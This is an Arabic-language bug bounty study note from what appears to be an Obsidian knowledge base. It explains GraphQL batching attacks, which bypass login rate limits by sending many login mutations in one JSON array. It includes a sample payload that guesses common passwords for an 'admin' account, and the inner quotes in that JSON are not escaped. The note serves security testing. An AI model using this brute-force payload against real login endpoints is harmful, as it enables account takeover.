> 🧭 **Obsidian Navigation**: [[README|🏠 الرئيسية]] / [[06-api-and-modern-web/README|🚀 واجهات API والويب الحديث]] / [[06-api-and-modern-web/02-graphql/README|📁 02-graphql]]

---

# ⚡ هجمات التجميع وتجاوز الصلاحيات في GraphQL (Batching Attacks)

> **المرحلة**: 06.2 | **الخطورة**: High | **متوسط المكافأة**: $1,000 - $3,500

---

## ⚡ تخمين كلمات المرور أو الأكواد عبر مصفوفة استعلامات
إذا كان السيرفر يمنعك من إرسال أكثر من 3 محاولات تسجيل دخول عبر HTTP:
- أرسل 1000 محاولة في طلب HTTP واحد داخل مصفوفة JSON:
```json
[
  {"query": "mutation { login(user: "admin", pass: "123456") { token } }"},
  {"query": "mutation { login(user: "admin", pass: "password") { token } }"},
  {"query": "mutation { login(user: "admin", pass: "admin2026") { token } }"}
]
```
الواجهة الأمامية تعتبره طلباً واحداً، بينما محرك الـ GraphQL ينفذ الـ 1000 استعلام داخلياً متجاوزاً الـ Rate Limit تماماً!
